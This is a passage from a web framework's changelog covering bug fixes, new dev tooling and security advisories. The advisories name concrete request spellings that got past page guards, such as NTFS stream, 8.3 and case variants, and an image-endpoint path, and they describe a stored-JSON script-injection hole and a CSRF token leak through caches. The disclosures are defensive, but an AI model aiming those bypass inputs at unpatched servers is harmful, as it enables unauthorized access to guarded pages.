  code, as in `/[)}]/`, when its statement ends with no `;` either, or when a second `/` follows
  later on its line and its text ends in an operator character, as in `/\d+/`, or in a word such as
  `throw`. In a method of an object or a class written after the component, `let seen: boolean`,
  `/[)}]/.test(text) && mark();` and `batch { ... }` on three lines are one such case. A declaration
  with its name on the keyword's line, or a block keyword with its `{` on the keyword's line, fails
  the build with the same `[PARSE_ERROR]`. A block keyword with its `{` on the next line and no
  `with` clause builds, because an expression, a line break and a block is JavaScript, and so does a
  declaration whose name stands on the line after the keyword where that line is a statement by
  itself, as `extra = k;` after `state` is. The keyword is then a plain name at run time: the page
  throws that `batch` or `state` is not defined, or, where the module lowers another `batch` or
  `untrack` and so imports the helper of that name, the block runs with no error, its writes not
  batched or its reads tracked. azeroth-tsc reports the unknown name; the build's type check does
  not. Code that built before can end up this way in three cases: after the cast with such a second
  `/`, after the divided regular expression, and after a regular expression that is read as a
  division. Write the `;` that `let seen: boolean` lacks, put the regular expression in parentheses,
  as in `(/[)}]/).test(text) && mark();`, which reads it right after a no-break space and before a
  glued `/` too, or put the cast in parentheses, as in `(size as Box<number>) / 2`.

- **Data carrying `__hydrate: true` no longer stops hydration.** A hydration descriptor was
  recognized by an `__hydrate` field, so such data in a hole or as a child made `hydrate()` throw
  `child.hydrate is not a function` and stop there, and no element after it got its handlers or
  updates. Descriptors carry a private brand now, and the data shows as the text the server wrote.

- **The server root renders as any child does.** `renderToString` and `renderToStream` wrote the
  root with `String()`: a hole as its function source, `null`, `undefined` and `false` as words and
  a nested array as comma-joined text, and hydration then discarded the server nodes, silently in
  production. A component whose body has no markup was served as the text `null`. The root now goes
  through the child serializer, so a hole renders its value, an empty value renders nothing and a
  nested array is walked. Element roots and arrays of elements render byte-identical.

- **A redact rule now reaches class instances, `toJSON()` results, nested errors and an error's
  cause, at any depth.** A rule stopped at plain objects six levels down, although a bare name was
  documented to match at any depth, so a class instance's own fields, a `toJSON()` result, an error
  nested inside a field (an undici `ResponseError`'s response headers, an `HttpError`'s `headers`)
  and an error's `cause` holding data were written in cleartext. Each value is now read as JSON
  writes it, a rule naming the cause slot (`cause`, `err.cause`) hides the whole cause, and a cause
  that is data is matched where it sits (`err.cause.token`); a field that is itself an error is
  still written as its name, message and stack. Under a rule, bound context is read once, when it is
  bound, as far as the rule reaches, as the NDJSON face always held it, so under a bare-name rule a
  context object changed after `child()` is never written with a key no rule read, and a sink
  receives a `toJSON()` result in place of a value the rule reaches (see Changed).

- **A field value no longer makes a log call throw, and a cyclic value under a rule is given up at
  its first cycle.** A throwing getter among the fields or nested under a redact rule, a
  revoked Proxy, and `log.info('m', null)` threw out of the log call; the field is now written as
  `[unserializable]`, as it is when JSON cannot write it, the other fields are kept, and `null`
  logs no fields. Under a rule a cyclic value was walked along every path six levels deep, so a
  densely linked graph cost seconds per line, and the record kept the original object below the
  cycle, which the console face printed with its secrets; the field is now given up at the first
  cycle, where JSON gives it up. A field is given up the same way when what a rule reaches in it is
  nested more than 4096 levels deep, is built as it is read, or holds more than 1048576 objects (a
  shared object counted once per path, as JSON writes it).

- **A router entry key no longer repeats across the documents of a tab.** Each document counted its
  entry keys from `az1`, while the browser keeps the stamps of a tab's entries across a reload and
  across a back or forward that loads a new document, so a navigation in the new document could mint
  the key of an earlier entry. A push or replace that minted the key of the entry it left skipped
  scroll handling (no scroll to the top, no `scrollBehavior` call, no `scroll: true`), a pop back
  across it skipped it too (no restore, no `scrollBehavior` call), and a `scroll: false` on it
  stayed armed for a later pop; a pop to an earlier entry could be scrolled to the position recorded
  for the entry that took its key. Each document now mints its keys under a random prefix of its
  own, from `crypto.getRandomValues()` or else `Math.random()`, so a document no longer mints a key
  another document of the tab minted. On a host that offers neither while the runtime loads, keys
  repeat as before, and entries an earlier build stamped keep their keys. A key now reads like
  `az4k9x0q7m-1` and differs between loads and test runs: compare keys with each other, not with a
  literal.

- **`createResource` treats an undefined seed as no seed.** A resource given
  `{ initialValue: undefined }`, which is what a page seeded from its loader passes while that
  loader has no value yet (on a client navigation into the page, or a `render: 'client'` load),
  counted as seeded: it never fetched, `loading()` never turned true and the page stayed empty, and
  with a `cached` fetcher the undefined was written into the shared entry, so other readers of that
  key did not fetch either and an in-flight one was aborted. `initialError: undefined` made
  `error()` read undefined, which `error() !== null` reports as a failure, and `initialError: null`
  counted as a failure seed, so the resource never fetched. A seed is now decided by its value:
  undefined is no seed, `null`, `0`, `''` and `false` still seed, and an `initialError` of
  undefined or `null` is no failure. On a server-rendered page whose loader failed or declared
  `notFound()`, a resource seeded with `initialValue: loader.data()` alone now fetches like an
  unseeded one; pass `initialError: loader.error()` beside it to keep that level unfetched. A
  loader that resolves undefined reads `null` there (see Changed), and `null` seeds. Code that
  passed `initialValue: undefined` to start a resource settled and empty now fetches at mount;
  pass `initialValue: null` with a type that admits null.

- **A change `createMutation` promoted is no longer undone by a fetch that was already in
  flight.** When the server accepted a write while a fetch of the same entry was on the wire, that
  fetch's answer, which can predate the write, replaced the promoted value: two quick adds showed 1
  with the server at 2, and in an app with a router that stayed until the entry's next fetch. The
  landing now discards that fetch and, while anything reads the entry, fetches it again, so the
  screen ends at the server's value and an awaited `refetch()`, `revalidate()` or one-shot read
  that the landing interrupted resolves at that new fetch.

- **`revalidate()` and `router.revalidate()` wait for fresh data while a fetch of the same entry
  is in flight.** In an app with a router, a revalidate called while a fetch begun since the router
  last committed a location was in flight returned at once and changed nothing: during the page's
  first load, the refresh of a stale server-rendered page, a background revalidate's fetch or the
  first fetch of a cached resource a page mounted. After a write the screen kept the answer that
  predated it, and an enhanced `<Form>` reported success over stale data. The call now marks the
  entry and, while something subscribes to it, resolves when a fetch begun after the call settles,
  as it already did without a router and during a client navigation's own loader fetch; a write that
  lands during the wait moves it to the fetch that follows the write. An entry nothing subscribes to
  is marked and the call returns at once. A direct read already in flight can receive that fetch.
  A direct read that arrives after the mark waits for a newer fetch. In development, editing the module of
  a cached fetcher left such an entry with the old code's data until its next fetch, although the
  log said it was invalidated; it now refetches through the new code.

- **Parallel `createMutation` runs no longer keep counting a confirmed change twice.** A run that
  finished while an earlier run was still pending kept projecting its guess over refetched data
  that already held its write, so two parallel adds showed 3 with the server at 2, and when the
  earlier run then failed or was cancelled, the guess stayed for good, even across an explicit
  revalidate. A guess the server confirmed now gives way to the first data fetched after it
  landed, a guess that lands over data that settled while its write was on the wire has that data
  fetched again, at once while something subscribes to the entry and otherwise by its next reader,
  and a confirmed guess waiting on a run that failed or was cancelled is folded into the value, or,
  when it cannot read that value, dropped with the entry fetched again, or, while the entry
  has no value yet, gives way to the first data fetched for it. While a run waits for its answer,
  and until data fetched after it landed arrives, its change can show twice over data that already
  holds it, as no client can tell without server versions.

- `azeroth test` ends a passing run with "all tests passed". It said "build complete".

- `azeroth doctor` looks for `shell: true` spawns in the `scripts/` directory of the project's root and of
  both halves, and names the directories it read. It looked in `server/scripts/` alone, so a fullstack
  project with its scripts at the root was told it had none, and a frontend project got no such check.

- An `azeroth` command refuses a positional argument it does not take, with exit code 2.
  `azeroth build -- --locales en` dropped it without a word and built, and the message for an unknown flag
  advised that very form. `azeroth-kit-prerender` names an argument it does not take and prints its usage,
  where it ended with a stack trace.

### Security

- **A link in a repository could point the `azeroth` commands at another project.** The CLI took any
  child folder with a usual name, such as `app` or `server`, for one half of a fullstack project, a link
  that leads out of the directory included, so `azeroth check`, `build` and `dev` ran there. Such a child
  does not count now, and the message names it. `--app <dir> --server <dir>` still takes any folder.
  `azeroth upgrade` rewrote the versions of a workspace member outside the directory, one that a link leads
  to included; it leaves the member alone now, and names it.

- **azeroth-tsc read and printed `.azeroth` files from outside the directory it checks.** The
  native engine compiled any `.azeroth` file an import named, and on both engines a reference
  directive, a `types` entry, `libReplacement`, a tsconfig `files` entry, discovery through a link
  or a file swapped for a link during a check could bring one in, so its types appeared in
  diagnostics. A `.azeroth` file is now read only when its real path is inside the checked
  directory: an import of an outside file reports TS2307 and a reference or an entry of the tsconfig
  TS6053, exactly as for a missing file. A monorepo that checks components across sibling packages has
  to run azeroth-tsc from a directory that contains them. The checked directory, its tsconfig and its
  installed packages are trusted; `.ts`, `.d.ts` and JSON files outside it, or linked into it, are read
  as `tsc` reads them.

- **An ISR page whose renderer guarded it kept serving its prerendered file to every visitor.**
  When the renderer's route table guarded a page that the table given to `mountPages` did not (a
  server-only upgrade against an older dist, or a renderer built over a different table), ISR's
  first render and every regeneration met the guard with no visitor, and only a render the guard
  let through marked the page guarded. A guard that vetoed, redirected or threw, or a loader under
  it that failed, left the page unmarked: the next request put the prerendered file back,
  answered 200 `public` and `stale` to anonymous and signed-in visitors alike for as long as the
  process ran, a failed regeneration kept a cached copy for every visitor, and with no
  prerendered file a signed-in visitor got the anonymous 401, 403 or redirect. A renderer from
  `createPageRenderer` now tells `mountPages` which urls its own table guards
  (`PageRenderer.guarded`), so such a url answers per request with `private, no-store` and
  `x-azeroth-cache: live` from the first request after every start, in every language, under each
  visitor's own identity, and its prerendered file and cached copy never answer, whatever the
  guard does. A plain or enumerated static page that table guards answers live the same way
  instead of serving its file, and the dev session forwards `guarded` to the pages it mounts. A
  wrapper that does not forward `guarded` but passes `createPageRenderer`'s results and throws
  through unchanged is caught at the page's first shared render in each process: a veto, a
  redirect, a refused off-origin redirect, a throw or a loader failure under a guard counts as
  finding the guard, as a render that passes it already did, and a throw counts for up to 64
  pages whose shared renders threw one object from one wait. The cached copy is dropped, every
  visitor waiting on that render renders again as themselves, and the page answers live from
  then on. Until that render, and again after a restart, its prerendered file, or a copy a
  persistent cache kept from an earlier process, still answers, for up to one `revalidate` window
  when it is younger than that. A renderer written by hand is caught only by a veto or by an
  outcome it stamps `guarded` itself, never by a throw: expose `guarded` on it. What such a page
  learns covers every spelling of its url (`/m/`, `/%6D`) and is kept for the life of the
  process, and a page that has learned 1000 guarded paths stops seeding from its prerendered
  files, so a flood of vetoed urls cannot bring back a learned page's file or a copy cached under
  another spelling. A prerendered file seeds only the url that names it exactly, so on a
  case-insensitive disk `/q/VIP`, an 8.3 name or a `::$INDEX_ALLOCATION` spelling of a
  parameterised ISR page's url no longer answers with the file of a guarded `/q/vip`.
  `PageResult`'s `redirect`, `error` and `refused-redirect` arms now carry `guarded` under the
  same rule as `html` and `stream`, and `PageRenderer.guarded` and every arm's `guarded` take
  `undefined`, so a wrapper passes them on as they are under `exactOptionalPropertyTypes`. Build
  the renderer and `mountPages` from one table, and make a guarded page `render: 'server'`.

- **A page's prerendered file was served by its file url.** The catch-all file handler served an
  ISR page's `index.html` or `index.<lang>.html` to any request that named it, with no guard
  gate and no revalidation, and on Windows through case, 8.3 and NTFS stream spellings too
  (`/m/INDEX.HTML`, `/M`, `/m/index.html::$DATA`). It also served the file an older build left
  for a page that a guard in either table now covers, whatever the page renders now,
  `render: 'server'` included, so the page url answered 403 while `/report/index.html` answered
  200 `public`. The `/assets` mount served a page's file under it as `immutable` for a year, an
  enumerated static page served a guarded url's file to a case, 8.3 or stream spelling of that
  url (`/q/VIP` for a guarded `/q/vip`), and the image endpoint (`images: true`, on in the
  fullstack template) served it, like any file under the client directory, to
  `/_image?src=/m/index.html` with `public, max-age=31536000, immutable`. A request the
  filesystem resolves to such a file now gets the 404 a missing file gets there (JSON under
  `/assets`, elsewhere the app's 404 page for a navigation), `/index.html` of an ISR or guarded
  home included, judged on the client directory as it resolves at that request, so one
  re-pointed while the process runs is judged too. An enumerated static page serves its file
  only to the url that names it exactly, and `/_image` answers 404 for a local source that is
  not an image. The page still answers at its own url. Every other file under the client
  directory is served as before, a non-ISR page's own file under an ISR pattern
  (`/about/index.html` beside `/:slug`) included, apart from the `index.html` copies and
  `/_image` sources the Changed entry above names.

- **`csrfCookie` no longer hands one visitor's CSRF token to every visitor through a shared
  cache.** It minted the token cookie on every GET that arrived without one, including ISR pages
  (`public, max-age=0, must-revalidate`, on the miss and the hit), prerendered files, hashed
  assets and streamed pages (`no-cache`), so a CDN that stored one of those responses replayed
  that visitor's `Set-Cookie` to everyone after, and the double-submit token stopped telling
  visitors apart. It now mints only on a response no shared cache may store (`private` or
  `no-store`), marks a response that names no cache policy `private` as it mints, and leaves every
  other response without a cookie (`public`, `max-age`, `s-maxage`, `no-cache` or `Expires`
  alone). A CDN's own field counts too: `CDN-Cache-Control`, any vendor `*-Cache-Control` field
  (`Cloudflare-CDN-Cache-Control`, `Akamai-Cache-Control`), `Surrogate-Control` or
  `Edge-Control` without `private` or `no-store` means shared, whatever `Cache-Control` says.
  The page `mountPages` renders for a first visit mints by the same rule, on a GET only, and when
  a layer inside `csrfCookie` makes that page shared, `csrfCookie` drops the page's token cookie
  and keeps any other. It judges only what the layers inside it set, so list it before every
  layer that sets `Cache-Control` or a CDN field (any `*-Cache-Control`, `Surrogate-Control`,
  `Edge-Control`). A `pipeline()` layer runs outside every `app.use` layer, so when a
  `pipeline()` layer sets one, put `csrfCookie` in `pipeline()` ahead of it.

  A visitor who lands on a cached page gets the token from `GET /__azeroth/csrf`, which `csrfCookie`
  answers under any path prefix with `204 private, no-store`; keep every cache off that path. To a
  request from the page's own origin (`Sec-Fetch-Site: same-origin`, or none over plain http on a
  host other than loopback, where browsers send none; and `Origin` absent or its own) the answer
  also names the cookie `csrfCookie` compares and its token, `x-azeroth-csrf-cookie:
  <name>=<token>`; a request another site or origin sends gets no such header. A token the request
  already holds is named only when it is made only of letters, digits, `-` and `_` and is the only
  value under that name (a second one came from another host), and is then set again beside it, so a
  cache that keeps no answer carrying `Set-Cookie` keeps no token either. `<Form>` and the typed
  client ask it before a write when the browser holds no token cookie, sharing one request, once per
  form and once per client, and post the token the answer names: the first write lands before the
  browser shows the new cookie (WebKit can show it late), and a cookie another server left on the
  same host never rides. A form or client asks again once the cookie that answer named has gone, as
  after a logout, and one that only joined another's ask posts that answer's token once and does not
  keep it, since two servers on one origin can read two names. Where the browser has Web Locks, one
  ask runs at a time across the origin's tabs, so two tabs that write at once post one token; a tab
  holds that lock at most five seconds over an ask that has not settled, and one that waits ten
  seconds for it, or is refused it, asks without it. With the default names only a lone
  `__Host-azcsrf` equal to any token the page rendered counts as held, so a plain `azcsrf` a sibling
  subdomain planted, one a `secure: false` run such as `azeroth dev` left on the same host, or a
  `__Host-azcsrf` a local production run left beside the `azcsrf` `azeroth dev` reads, cannot stop
  the ask; under `secure: false` that is one extra request per form and per client. Where no pair is
  named, behind a proxy that drops the header or in a browser that sends no `Sec-Fetch-Site` over
  https or on loopback (Safari before 16.4, Firefox before 90), they post the cookie they hold,
  `__Host-azcsrf` first. No ask runs for a write to another origin and nothing is filled into it; a
  token the page already holds still rides `<Form>`'s rendered field and the typed client's header.
  The typed client asks under its `baseUrl` and, when nothing answers there, under the page's own
  path on the page's own origin, so a server that answers that `baseUrl` apart from the pages (one
  origin, two servers behind a proxy) needs no `csrfCookie` of its own. A `fetch` transport given to
  `createClient` carries that ask: where the test has a `document`, the `baseUrl` is on the page's
  origin and no token cookie counts as held, a test double sees `GET <baseUrl>/__azeroth/csrf`
  before the first action, and `GET <page path>/__azeroth/csrf` after it when it answers that with
  an error. Answer by path rather than by position, or create the client with `csrf: false`.
  `csrfCookie` is required for a write from a cached page: `mountPages` does not answer the ask, so
  without `csrfCookie` that write stays refused 403. `csrfProtect` and the form check are unchanged.

  **This breaks a client of your own that mirrors the cookie by hand** when every answer
  `csrfCookie` gave it before its first write was one a shared cache may store (such as a cached
  page, an `sse()` stream, or JSON whose `Cache-Control` has neither `private` nor `no-store`, or
  that carries `Expires` or a CDN field): it posted the token that answer's `Set-Cookie` handed
  out, which is the leak, and it is now refused 403. Have it send `GET /__azeroth/csrf` once
  before its first write and post the token that answer's
  `x-azeroth-csrf-cookie` names, or the cookie it set when it names none: WebKit over plain http can
  show the new cookie too late for that write. A write can also be refused 403 in rare setups. Where
  no pair is named, behind a proxy that drops that header or in a browser that sends no
  `Sec-Fetch-Site` over https or on loopback: a `<Form>` in `azeroth dev` after a local production
  run on the same host, one whose renamed cookie sits beside a default-named one, and, in WebKit
  without Web Locks, a first write right after the ask. On one origin served by two `csrfCookie`
  servers that read different cookie names: the first write of a `<Form>` or typed client that joins
  the other server's ask, once. Behind a cache that stores `/__azeroth/csrf` against its `private,
  no-store`: a later visitor's first write; over plain http on a host other than loopback that
  stored answer also names the token of the visitor who filled it. In a browser without Web Locks
  (Safari before 15.4, or plain http on a host other than loopback): one of two first writes two
  tabs start at the same instant.

  After upgrading, purge everything your CDN stored for the site, not only the HTML: a copy
  stored before the upgrade keeps replaying the old `Set-Cookie` until it expires, which for a
  hashed asset (`immutable`, a year) outlives any redeploy that keeps its name, and a prerendered
  or `public/` file revalidated with a 304 keeps it for as long as its ETag holds. A token a cache
  already handed out stays valid for the browser session that holds it, because the check is
  stateless; the origin check still refuses it from another site in every browser that sends
  `Origin` or `Sec-Fetch-Site`.

- **An ISR page could cache a value the triggering visitor's request put in an async-context
  store.** ISR's first render and every regeneration ran in the async context of the request that
  triggered them, so a loader that read an `AsyncLocalStorage` store the app entered per request
  (a session, user or tenant store entered by middleware on the App or by a wrapper around it)
  wrote that visitor's value into the public entry every later visitor was served. This completes
  the 2.1.0 fix "A cached page could carry the identity of whichever visitor happened to render
  it", which made the framework's own request state neutral but left a store the app owns
  reachable. Shared renders of pages mounted at startup run in the async context they were
  mounted in, never in a visitor's (see Changed).
  Entries a persistent page cache wrote before this release may hold a visitor's value until they
  regenerate; clear the cache directory when upgrading without a client rebuild.

- **A server process running two copies of `azerothjs` refuses to serve instead of sharing state
  between visitors.** When the SSR bundle inlined its own `azerothjs` (every fullstack scaffold
  from 1.0.0 through 2.1.0-beta.2 shipped `ssr: { noExternal: true }` with no `external`),
  `@azerothjs/http` scoped each request on the installed copy while loaders, guards and renders ran
  on the inlined one, at its process-wide default scope. A loader that called your api in process
  answered 500, and an app-level `store` touched in a loader was one instance for the whole
  process: every visitor got the first visitor's state, with 200 and `private, no-store`, from a
  green build. `createPageRenderer` marks its renderer with the runtime it renders on.
  `mountPages`, the dev session (on its first entry load) and the prerender pass refuse a renderer
  from another copy, and `createPageRenderer` refuses when the entry's compiled code is bound to
  another copy. A store-scope read that lands on the default scope while another copy has a
  request or work unit open throws, which covers servers that mount a renderer by hand. The
  message names the three causes: an inlined runtime, one install loaded through two spellings of
  its path (an 8.3 short name or a lower-case drive letter; under the current scaffold config a dev
  server launched that way leaked), and two installed copies. The runtime-contract handshake
  compares versions only, so it could not see two copies at one version. `azeroth` commands also
  run from the canonical spelling of the working directory, so `azeroth dev` launched from a
  lower-case drive letter or an 8.3 short name loads the runtime once. **If your app was
  generated before 2.1.0 and never added `external: ['azerothjs']`, its build fails at the
  prerender step and its server refuses to start; this holds for a kit app that only prerenders,
  too.** Add `external: ['azerothjs']` beside `noExternal: true` under `ssr` in
  `application/vite.config.ts`. Vite checks `external` before `noExternal`, so this works with the
  boolean and the array form.

- **Data shaped like finished markup was written as raw HTML.** `isSSRNode` trusted any object
  carrying `__ssr: true`, so an object from `JSON.parse`, a database column or an external API,
  rendered in any child position (for example a static child, a hole, an array, an `<option>`, a
  `<For>` row, a `<Show>`, `<Switch>` or `<ErrorBoundary>` branch, a `<Portal>`'s or an island's
  content, or a Suspense boundary, buffered or streamed) or as the server root, was written
  unescaped, and stored or reflected JSON could run script in the page. Only the object `ssr()`
  returned is finished markup now. Every other object, including a copy, a clone, a Proxy or a JSON
  round trip of an `ssr()` node, is escaped like any other value, and its `html` is never written,
  as markup or as text. To mark a copy of a node your own code made, call `ssr(copy.html)`; never
  call it on data. A string returned as the server root or as a member of a fragment root
  (`renderToString(() => [header, text])`, or a component that returns one) was also written
  unescaped and is now escaped.

- **A config object's secrets were written in cleartext by `@azerothjs/logger`.** `loadConfig`
  hides a `{ secret: true }` value from `JSON.stringify` and `util.inspect`, but the logger wrote a
  fields object key by key and never asked its `toJSON`, so `log.info('boot', config)`,
  `log.child(config)` and `createLogger({ fields: config })` wrote every secret with no redact rule
  at all, and `log.info('boot', { config })` wrote the other secrets as soon as a redact rule named
  any one config key. A fields object is now read as JSON reads it, `toJSON()` result included,
  and redaction reads the same form, so the config's secrets stay `[redacted]`.

## [2.1.0] - 2026-09-19

### Added

- **`@azerothjs/kit/dev` - development runs the same page mount production does.**
  `devPages({ root, entry, pages, routes, app })` creates a vite server in middleware mode over
  the application half, loads the SSR entry from SOURCE, and mounts the pages with `mountPages`:
  the same call, the same route table, the same renderer. It returns a `DevSession` - `app` (the
  `App` a pipeline wraps), `before` (the connect middleware `serve` takes), `attach(server)` and
  `close()` - and the entry module keeps the two exports everything else already reads, `routes`
  and `renderPage`. The session reloads that entry, re-reads `index.html` and re-mounts the pages
  on the first request after a change; a first build that fails answers an html navigation with a
  readable error page naming the file, the line and the frame, and every other request with the
  app's own error envelope, while a LATER failure keeps the previous build serving and prints one
  line saying so. The process never exits for an application error.

  `attach(served.server)` is the part with no second socket in it. Vite is handed a relay it never
  listens on, so the HMR client dials the page's own origin and the app's own server forwards the
  upgrade: no port to bind, none to collide with, and a tab survives the server process restarting
  under `node --watch` - it reconnects and reloads itself, which an HMR port that moves per restart
  cannot do. A misconfiguration that vite itself reports nothing about is refused at startup naming
  the setting and the config file: `server.proxy`, a `base` other than `/`, `server.watch: null`,
  and `port`, `clientPort` or `host` under `server.ws` or its deprecated `server.hmr` spelling.
  The kit declares NOTHING about vite - no dependency, and no peer, optional or otherwise - so the
  copy the app itself installs is the one loaded, and a production image built with
  `npm ci --omit=dev` carries none.

- **`@azerothjs/kit/dev/entry`, a vite-free module exporting `SSR_SOURCE_ENTRY`.** One name for
  the SSR entry as it exists in source (`src/entry.server.ts`), importable by anything that must
  not pull vite in. The CLI's plan exports the constant it had kept private and the plan suite
  pins the two equal, so the build step and the dev session can no longer drift apart.

- **`KitOptions.shell`** - the document html as TEXT, in place of `clientDir`, for a mount with no
  built client on disk. Every page mounts and renders as it does in production, minus what only a
  build can provide: static pages render live, the asset and `/assets` handlers are not registered,
  `/index.html` is the app's own 404, `cache` is ignored, and `images` is a mount error naming the
  fix (register `/_image` on the server). Mount-time validation is unchanged and runs against the
  mode the route DECLARES, so a static page with an `action` and a static page under a guarded
  chain are the same refusals they are in production.

- **A declared dev capability, `"azeroth": { "dev": "server" }` in a fullstack root.** With it
  `azeroth dev` plans ONE step - the server half, which now serves the client itself - instead of
  a server step plus a vite step; a root resolved through `--app`/`--server` overrides cannot opt
  in, and the plan says so. `azeroth doctor` gains two checks: whether the declared capability is
  actually backed by an `@azerothjs/kit/dev` import in the server entry (a warning, since a session
  factored into another module is legitimate), and which copy of vite the session will really load,
  reported with its version beside both halves' declared ranges.

- **`revalidate(path)`, exported from `@azerothjs/kit`.** One function, no handle and no key
  format: it marks a page so the next reader of any copy of it renders fresh, for a write that
  changes what ANOTHER ISR page shows - an api route that edits what `/book` renders. The path is
  the app's own in any spelling (decoded or encoded, with or without a trailing slash, params
  filled in, no language prefix, a query ignored), and one mark covers every key of that page. The
  ledger is process-WIDE, so an api route registered before the mount reaches it and so does the
  dev session, and process-LOCAL, so an operator behind several instances calls it on each. It
  keeps the newest 4096 marked pages (a re-mark counts once): a page marked before 4096 other
  distinct pages drops out, so a copy of it never re-read since the write can serve again until
  its window expires. `mountPages` still returns `void`. Import it explicitly: `azerothjs` exports
  a `revalidate` of its own, which refreshes a `cached()` fetcher and throws on a string.

- **`request` on loader and guard arguments.** A server render answers a real `Request`, and every
  loader and every server-side guard now receives it, beside `params`, `query` and `signal`, so a
  page can read the visitor's cookie where it decides what to render. It is null in the browser,
  where the client router passes null rather than a synthesised request - `parseCookies` on one of
  those answers `{}` where the visitor's jar was meant - so a guard that reads identity must fail
  CLOSED on null: null means the browser, which authorizes nothing, and the server has already
  decided the same question. Every server guard walk carries it, the page GET and a page action's
  authorizing walk alike, so the two walks of one POST cannot disagree about the same visitor.
  The other null case is a render whose output is shared:
  ISR regeneration and the build-time prerender have no visitor to read.

- **`useRequest()`, exported from `azerothjs`.** The same request from inside a component, which
  takes no arguments to carry it. Non-null in a server guard walk, a loader, a per-request
  render and its `<Suspense>` continuations, and a page action body, which its POST's authorizing
  walk installed the request for; null in the browser, in a shared render and in a background work
  unit. One hazard governs whether to call it at all: it
  is null in the browser, so markup rendered FROM it cannot hydrate, because the client rebuilds
  the same component with no request and produces different output. The supported way to SHOW
  identity is to read it in the loader and let the value ride the handoff; this read is for
  server-only decisions that hydrate to identical markup.

- **The typed api client reaches your own api in process.** A client with a relative `baseUrl`,
  called while a page request carrying the api is being answered, dispatches through that `App`
  with `app.handle` instead of opening a socket, with the visitor's `cookie`, `authorization` and
  `accept-language` forwarded and the page's `AbortSignal` attached. It is decided per call and
  switched on by nothing: an explicit `ClientOptions.fetch` still wins and still resolves against
  its own inert base, an absolute `baseUrl` still goes over the wire - absolute meaning a scheme in
  any case or a leading `//` - and GET and HEAD are the only methods served, at the page's own
  origin only. Both rules are refused by name at the call site and again in the dispatcher, because
  a write dispatched in process would carry a forwarded cookie through the App's own guards while
  the edge pipeline around it never ran, and another authority's url is not this App's to answer.
  The sub-call is a real nested request root with its own stores,
  cleanups and cache, and where it declares a `responseTimeoutMs` the deadline it keeps is the
  tighter of that and the enclosing root's REMAINING time, so a page half way through its budget
  cannot open a sub-call with a fresh full one. Which api it reaches is decided by registration -
  the dispatching App's, else the enclosing root's - so a gateway delegating to a sub-app and a
  dev session nesting two Apps both resolve with no mount option to set.

- **`forwardIdentity(from, to)`, exported from `@azerothjs/http`.** The allowlist that transport
  uses, public for a host building a dispatcher of its own: `cookie`, `authorization` and
  `accept-language` are copied onto the outgoing request where the call has not set them itself, so
  a header the call supplied wins; the correlation id is stamped from the trusted request id rather
  than the inbound header, which a client can forge; and everything else is refused by
  construction: `host`, `content-length`, the hop-by-hop set, `origin`, `referer`, `sec-fetch-*`,
  `x-forwarded-*`, conditional and range headers, the csrf header and `accept-encoding`.

### Changed

- **The missing-semicolon diagnostic names the shape it detects.**
  `azeroth/unterminated-declaration` reported markup at the top level of a declaration value as a
  missing terminator, which is the right advice for one of the two shapes that reach it and the
  wrong advice for the other. It says what it found - markup at the top level of a value is not
  part of the value - and gives each case its fix: end the declaration with `;` before markup that
  is the component's render, wrap markup that is the declaration's own value in parentheses. The
  general missing-`;` message, for a declaration with no markup after its value, is unchanged.

- **`KitOptions` is a union: exactly one of `clientDir` and `shell`.** Neither and both are now a
  compile error for a typed caller and a mount-time throw for an untyped one, which two plain
  optionals could not do - both bad cases compiled silently. A literal mount is unchanged, in
  behaviour and in types. It IS a breaking type change for a helper shaped as
  `Partial<KitOptions>` or spread into a mount: such a helper takes
  `Partial<Omit<KitOptions, 'clientDir' | 'shell'>>` instead (three in-repo test helpers did).

- **`Plan.notes` carries a level beside each note.** The element type is no longer a bare string,
  which a reader of the exported `Plan` sees. The conductor renders a warning note inside the live
  frame where it will be read, and `--print` and `--raw` keep today's dim single-line form.

- **`plan.ts` exports `KIT_SSR_ENTRY`.** It was module-private while the kit published the same
  path under its own name; exporting it is what lets the suite assert the two are one string.

- **A scaffolded fullstack app develops in ONE process, on ONE origin.** `npm run dev` starts the
  server half on `:3000`; the server half runs vite inside itself and serves every page through
  the same mount it uses in production. There is no `:5173`, no proxy block in
  `application/vite.config.ts`, and no second HMR port - HMR rides the app's own server, a
  component edit applies in place, and a server-half edit restarts the process and the open tab
  reconnects and reloads itself. `HOST` joins `server/.env.example` (`127.0.0.1` by default,
  `0.0.0.0` to reach dev from another device), the halves' own `dev` scripts are gone (the root is
  the one entry point), and the server half declares `vite` as a devDependency at the
  application's exact range, so the production image still installs none.

  An existing app adopts it by hand, and the list is short: extract `registerApi(app)` out of
  `buildApp` and drop the `/_image` route and the `pages`-undefined arm from `app.ts`; in
  `main.ts` build the session in the dev branch (with `/_image` in its `routes` callback), wrap
  `session.app` in the pipeline, pass `before: session.before` and the dev-only `hostname` to the
  one `serve` call, call `session.attach(served.server)` after it and `session.close()` from the
  shutdown handler; delete the `server` block from `application/vite.config.ts`; add the capability
  field to the root manifest - without it dev silently keeps two steps - and `vite` to the server
  half; add `HOST` to `.env.example`; point `installDevtools` at `location.origin`; and `Omit` the
  two keys in any helper that spreads a `Partial<KitOptions>` into a mount.

- **A relative-`baseUrl` api call with no origin to resolve against throws a named error.** On a
  server such a call used to resolve against `http://localhost` and fail as `TypeError: fetch
  failed`, which names nothing you can act on. It now throws before either self-selected transport
  is chosen, listing every cause: no api registered on this App or any enclosing request root; no
  request root around the call, and a work unit such as ISR regeneration, a cron job or a ws
  handler is not one; a call from outside a guard walk, a loader or a per-request render; a
  build-time prerender, which answers no request; or an SSR bundle that
  resolved its own second copy of `azerothjs`, so the host installed the ambient request on the
  other copy - check `ssr.external`. The only shape this moves is one that already failed.

- **A page that consults the visitor is answered `private, no-store`.** Reading `request` in a
  loader or a guard, a non-null `useRequest()`, or a call to your own api in process now marks that
  render a function of (URL, identity), and `@azerothjs/kit` refuses to cache, persist or share
  it - the treatment a guarded page already received. Destructuring the loader arguments counts as
  a read; the over-approximation costs a page shared cacheability it might have kept, never its
  correctness. One residual on a streamed page: its headers leave with the shell, so a read inside
  a `<Suspense>` continuation cannot raise the mark, while loader-phase and main-pass reads are
  complete before the first byte and do.

- **The runtime contract moves to v4 - compiled output and the runtime must come from one
  version.** A direct write to a `state` emits a call an older runtime does not have, so
  `EMITTED_CONTRACT_VERSION` and `RUNTIME_CONTRACT_VERSION` both move 3 -> 4 and the workspace
  moves to 2.1.0-beta.3. Lockstep releases cover the normal case; what this affects is PREBUILT
  compiled output - a published `.azeroth` library's `dist`, or a stale application bundle -
  which fails at load with a message naming both versions instead of misbehaving components
  deep. Rebuild against a matched set: `azerothjs` and `@azerothjs/compiler` from one version.

